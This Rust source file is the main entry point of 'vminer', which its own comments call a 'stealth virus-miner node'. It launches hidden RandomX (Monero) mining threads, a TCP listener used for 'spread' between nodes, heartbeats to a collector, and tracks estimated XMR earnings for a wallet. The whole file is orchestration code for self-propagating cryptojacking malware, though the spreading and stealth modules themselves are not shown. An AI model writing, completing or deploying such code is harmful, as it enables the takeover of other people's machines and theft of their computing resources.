//! vminer daemon — the stealth virus-miner node.
//!
//! Lifecycle:
//! 1. Load `config.toml` (or `--config <path>`).
//! 2. Load or create the persistent node identity.
//! 3. Spawn stealth RandomX mining threads.
//! 4. Start the TCP listener (spread) and the collector heartbeat loop.
//! 5. Periodically write this node's state file for the console.

use std::path::PathBuf;
use std::sync::Arc;
use std::thread;
use std::time::{Duration, SystemTime, UNIX_EPOCH};

use vminer_core::miner;
use vminer_core::spread::{self, NodeNet};
use vminer_core::{identity, state};
use vminer_proto::{Config, NodeState, PROTOCOL_VERSION};

/// How often the daemon refreshes its state file.
const STATE_WRITE_SECS: u64 = 5;

fn main() {
    let config_path = parse_config_arg();
    let config = load_config(&config_path).unwrap_or_else(|e| {
        eprintln!("[vminer] config {}: {e}", config_path.display());
        std::process::exit(1);
    });

    // Resolve state dir relative to the config file's directory.
    let state_dir = resolve_state_dir(&config, &config_path);

    let node_id = identity::load_or_create(&state_dir).unwrap_or_else(|e| {
        eprintln!("[vminer] identity {}: {e}", state_dir.display());
        std::process::exit(1);
    });
    let started_unix = now_unix();

    // The node id doubles as the RandomX cache key — private to this process.
    let stats = miner::spawn(config.mining.threads, &node_id.0, &config.mining.flags);
    let net = NodeNet::new(node_id, Arc::clone(&stats));

    spread::run_listener(Arc::clone(&net), config.network.listen_port);
    if let Some(collector) = &config.network.collector {
        spread::run_collector_heartbeat(Arc::clone(&net), collector.clone(), config.network.heartbeat_secs);
    }

    eprintln!(
        "[vminer] {} started: node {} listening on :{}, mining {} thread(s), wallet {}",
        config.node.name,
        node_id.short(),
        config.network.listen_port,
        config.mining.threads,
        config.wallet.address
    );

    // State-writer loop: keeps the console report fresh forever.
    loop {
        let total_hashes = stats.total_hashes();
        let node_state = NodeState {
            node_id,
            name: config.node.name.clone(),
            parent: *net.parent.lock().unwrap(),
            protocol_version: PROTOCOL_VERSION,
            started_unix,
            updated_unix: now_unix(),
            uptime_secs: net.uptime_secs(),
            total_hashes,
            hashes_per_sec: stats.hashes_per_sec(),
            estimated_xmr: miner::estimate_xmr(
                total_hashes,
                config.mining.assumed_network_hashrate,
                config.mining.block_reward_xmr,
            ),
            known_peers: net.peers.known(),
        };
        if let Err(e) = state::write(&state_dir, &node_state) {
            eprintln!("[vminer] state write failed: {e}");
        }
        thread::sleep(Duration::from_secs(STATE_WRITE_SECS));
    }
}

/// `--config <path>` or default `config.toml` next to the executable, then cwd.
fn parse_config_arg() -> PathBuf {
    let mut args = std::env::args().skip(1);
    while let Some(arg) = args.next() {
        if arg == "--config" {
            if let Some(p) = args.next() {
                return PathBuf::from(p);
            }
        } else if let Some(p) = arg.strip_prefix("--config=") {
            return PathBuf::from(p);
        }
    }
    // Next to the executable first (installed layout), then cwd.
    if let Ok(exe) = std::env::current_exe() {
        let candidate = exe.parent().map(|p| p.join("config.toml"));
        if let Some(c) = candidate {
            if c.is_file() {
                return c;
            }
        }
    }
    PathBuf::from("config.toml")
}

fn load_config(path: &PathBuf) -> Result<Config, String> {
    let text = std::fs::read_to_string(path)
        .map_err(|e| format!("read failed: {e}"))?;
    toml::from_str::<Config>(&text).map_err(|e| format!("parse failed: {e}"))
}

fn resolve_state_dir(config: &Config, config_path: &PathBuf) -> PathBuf {
    let dir = &config.paths.state_dir;
    if dir.is_absolute() {
        return dir.clone();
    }
    config_path
        .parent()
        .map(|p| p.join(dir))
        .unwrap_or_else(|| dir.clone())
}

fn now_unix() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0)
}